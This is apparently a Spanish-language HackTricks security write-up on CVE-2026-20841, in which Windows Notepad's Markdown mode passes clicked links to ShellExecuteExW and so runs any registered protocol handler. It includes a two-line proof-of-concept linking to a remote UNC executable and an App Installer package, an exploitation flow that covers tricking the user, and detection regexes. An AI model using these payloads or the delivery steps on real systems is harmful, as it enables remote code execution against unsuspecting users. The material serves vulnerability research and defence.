# <span class="translation-source-anchor" id="windows-protocol-handler--shellexecute-abuse-markdown-renderers"></span>Abuso de controladores de protocolo de Windows / ShellExecute (renderizadores de Markdown)

{{#include ../banners/hacktricks-training.md}}

Las aplicaciones de Windows que renderizan Markdown o HTML pueden pasar los destinos en los que se hace clic a `ShellExecuteExW`. Como ShellExecute ejecuta los controladores de URI y las asociaciones de archivos registrados, un renderizador necesita una lista de permitidos explícita, en lugar de suponer que todos los enlaces son HTTP(S). El comportamiento de Notepad que se describe a continuación corresponde a CVE-2026-20841 y no debe generalizarse a todos los renderizadores.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="shellexecuteexw-surface-in-windows-notepad-markdown-mode"></span>Superficie de ShellExecuteExW en el modo Markdown de Windows Notepad
- Notepad selecciona el modo Markdown **solo para extensiones `.md`** mediante una comparación fija de cadenas en `sub_1400ED5D0()`.<sup>[[1]](#references)</sup>
- Enlaces Markdown compatibles:
  - Estándar: `[text](target)`
  - Enlace automático: `<target>` (se muestra como `[target](target)`); por tanto, ambas sintaxis son relevantes para las cargas útiles y su detección.
- Los clics en los enlaces se procesan en `sub_140170F60()`, que aplica un filtrado débil y luego llama a `ShellExecuteExW`.
- `ShellExecuteExW` ejecuta **cualquier controlador de protocolo configurado**, no solo HTTP(S).<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="payload-considerations"></span>Consideraciones sobre las cargas útiles
- Cualquier secuencia `\\` del enlace se **normaliza a `\`** antes de llegar a `ShellExecuteExW`, lo que afecta a la creación de rutas UNC y a la detección.
- Los archivos `.md` **no están asociados con Notepad de forma predeterminada**; la víctima aún debe abrir el archivo en Notepad y hacer clic en el enlace, pero una vez renderizado, se puede hacer clic en él.
- Ejemplos de esquemas peligrosos:<sup>[[1]](#references)</sup>
  - `file://` para iniciar una carga útil local o UNC.
  - `ms-appinstaller://` para activar los flujos de App Installer. También podrían ser vulnerables otros esquemas registrados localmente.

### <span class="translation-source-anchor" id="minimal-poc-markdown"></span>PoC mínima en Markdown
```markdown
[run](file://\\192.0.2.10\\share\\evil.exe)
<ms-appinstaller://\\192.0.2.10\\share\\pkg.appinstaller>
```

### <span class="translation-source-anchor" id="exploitation-flow"></span>Flujo de explotación
1. Crear un **archivo `.md`** para que Notepad lo renderice como Markdown.
2. Incrustar un enlace con un esquema URI peligroso (`file:`, `ms-appinstaller:` o cualquier controlador instalado).
3. Entregar el archivo (por HTTP/HTTPS/FTP/IMAP/NFS/POP3/SMTP/SMB o similar) y convencer al usuario de que lo abra en Notepad.
4. Al hacer clic, el **enlace normalizado** se pasa a `ShellExecuteExW` y el controlador de protocolo correspondiente ejecuta el contenido al que hace referencia en el contexto del usuario.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="detection-ideas"></span>Ideas para la detección
- Supervise las transferencias de archivos `.md` a través de puertos y protocolos que suelen entregar documentos: `20/21 (FTP)`, `80 (HTTP)`, `443 (HTTPS)`, `110 (POP3)`, `143 (IMAP)`, `25/587 (SMTP)`, `139/445 (SMB/CIFS)`, `2049 (NFS)`, `111 (portmap)`.
- Analice los enlaces de Markdown (estándar y automáticos) y busque **sin distinguir entre mayúsculas y minúsculas** `file:` o `ms-appinstaller:`.
- Expresiones regulares orientativas del proveedor para detectar el acceso a recursos remotos:
```
(\x3C|\[[^\x5d]+\]\()file:(\x2f|\x5c\x5c){4}
(\x3C|\[[^\x5d]+\]\()ms-appinstaller:(\x2f|\x5c\x5c){2}
```
- La corrección del proveedor descrita por ZDI restringe los destinos aceptados a archivos locales y HTTP(S). Amplíe las detecciones a otros controladores de protocolo instalados según sea necesario, ya que la superficie de ataque registrada varía según el sistema.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias
- [1] [CVE-2026-20841: Ejecución de código arbitrario en el Bloc de notas de Windows](https://www.thezdi.com/blog/2026/2/19/cve-2026-20841-arbitrary-code-execution-in-the-windows-notepad)
- [2] [Prueba de concepto de CVE-2026-20841](https://github.com/BTtea/CVE-2026-20841-PoC)
- [3] [Microsoft Learn — `ShellExecuteExW`](https://learn.microsoft.com/en-us/windows/win32/api/shellapi/nf-shellapi-shellexecuteexw)

{{#include ../banners/hacktricks-training.md}}
